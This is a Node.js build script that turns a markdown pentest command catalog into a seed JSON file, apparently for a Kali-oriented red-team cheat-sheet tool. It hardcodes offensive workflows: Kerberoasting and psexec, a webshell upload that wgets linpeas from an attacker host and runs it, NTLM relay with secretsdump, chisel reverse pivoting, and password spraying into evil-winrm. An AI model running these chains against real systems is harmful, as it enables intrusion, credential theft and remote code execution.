#!/usr/bin/env node
/** Generate lib/seed-catalog.json from docs/COMMAND_CATALOG_PROPOSAL.md tables. */
import fs from "fs"
import path from "path"
import { fileURLToPath } from "url"

const root = path.join(path.dirname(fileURLToPath(import.meta.url)), "..")
const md = fs.readFileSync(path.join(root, "docs/COMMAND_CATALOG_PROPOSAL.md"), "utf8")

function parseRow(line) {
  if (!line.startsWith("|") || line.includes("---|")) return null
  const m = line.match(/^\|\s*([^|]+?)\s*\|\s*`([^`]*)`\s*\|\s*([^|]+?)\s*\|\s*(.+?)\s*\|\s*$/)
  if (!m) return null
  const [, name, command, description, tagsRaw] = m
  if (name === "Name" || !command) return null
  const tags = tagsRaw
    .split(",")
    .map((t) => t.trim())
    .filter(Boolean)
  if (!tags.length) return null
  const cmd = normalizeForKali(command.replace(/\\\|/g, "|"))
  return { name: name.trim(), command: cmd, description: description.trim(), tags }
}

function normalizeForKali(command) {
  return command
    .replace(/\bcertipy\b/g, "certipy-ad")
    .replace(/\bbloodyAD\b/g, "bloodyad")
    .replace(/\bcoercer\.py\b/g, "coercer")
    .replace(/\bligolo-ng agent\b/g, "ligolo-agent")
    .replace(/\b([A-Za-z0-9_-]+)\.py\b/g, (_, base) => {
      if (base === "linkfinder" || base === "cloud_enum" || base === "petitpotam") return `${base}.py`
      return `impacket-${base}`
    })
}

const entries = []
for (const line of md.split("\n")) {
  const row = parseRow(line)
  if (row) entries.push(row)
}

const workflows = [
  {
    name: "Kerberoast → crack → psexec",
    description: "Roast SPNs, crack hashes, shell with recovered cred",
    tags: ["Lateral Movement", "Kerberos", "Active Directory"],
    steps: [
      { step_number: 1, command: "nxc ldap {{dc}} -u '{{user}}' -p '{{password}}' --kerberoasting kerb.txt", comment: "Roastable SPNs" },
      { step_number: 2, command: "hashcat -m 13100 kerb.txt {{wordlist}}", comment: "Crack TGS (mode varies)" },
      { step_number: 3, command: "psexec.py {{domain}}/cracked_user:'password'@{{target}}", comment: "Shell with recovered cred" },
    ],
  },
  {
    name: "Web foothold → linpeas",
    description: "Find upload, drop webshell, run linpeas",
    tags: ["Exploitation", "Web", "Linux"],
    steps: [
      { step_number: 1, command: "ffuf -u {{url}}/FUZZ -w {{wordlist}} -fc 404", comment: "Find upload/admin" },
      { step_number: 2, command: "curl -F \"file=@shell.php\" {{url}}/upload.php", comment: "Upload webshell" },
      { step_number: 3, command: "curl '{{webshell}}?cmd=wget+http://{{lhost}}/linpeas.sh+-O+/tmp/l.sh'", comment: "Drop linpeas" },
      { step_number: 4, command: "curl '{{webshell}}?cmd=bash+/tmp/l.sh'", comment: "Run enum" },
    ],
  },
  {
    name: "Responder → relay → secretsdump",
    description: "Capture, relay NTLM, dump if elevated",
    tags: ["Exploitation", "Active Directory"],
    steps: [
      { step_number: 1, command: "responder -I {{interface}} -wrf", comment: "Capture hashes" },
      { step_number: 2, command: "ntlmrelayx.py -tf smb_targets.txt -smb2support -c whoami", comment: "Relay where signing off" },
      { step_number: 3, command: "secretsdump.py {{domain}}/admin@{{dc}} -hashes :{{hash}}", comment: "If relay elevated" },
    ],
  },
  {
    name: "Chisel reverse pivot",
    description: "Reverse SOCKS then scan internal via proxychains",
    tags: ["Lateral Movement", "Tunneling"],
    steps: [
      { step_number: 1, command: "chisel server -p {{lport}} --reverse", comment: "On attacker — listen" },
      { step_number: 2, command: "chisel client {{lhost}}:{{lport}} R:socks", comment: "On victim — reverse SOCKS" },
      { step_number: 3, command: "proxychains4 nxc smb {{subnet}} -u '' -p ''", comment: "Scan internal" },
    ],
  },
  {
    name: "NXC spray → winrm → loot",
    description: "Spray SMB, validate WinRM, interactive shell",
    tags: ["Exploitation", "Brute Force", "WinRM", "NetExec"],
    steps: [
      { step_number: 1, command: "nxc smb {{subnet}} -u {{userlist}} -p '{{password}}' --continue-on-success", comment: "Spray" },
      { step_number: 2, command: "nxc winrm {{target}} -u '{{user}}' -p '{{password}}'", comment: "Validated account" },
      { step_number: 3, command: "evil-winrm -i {{target}} -u {{user}} -p '{{password}}'", comment: "Interactive shell" },
    ],
  },
]

for (const w of workflows) {
  for (const s of w.steps) s.command = normalizeForKali(s.command)
  w.command = w.steps.map((s) => s.command).join("\n")
  w.is_multi_step = true
}

const skip = new Set(["Golden ticket note"])
const commands = [...entries.filter((e) => !skip.has(e.name)), ...workflows]

fs.writeFileSync(path.join(root, "lib/seed-catalog.json"), JSON.stringify({ generatedAt: new Date().toISOString(), commands }, null, 2))
console.log(`Wrote ${commands.length} commands (${workflows.length} multi-step)`)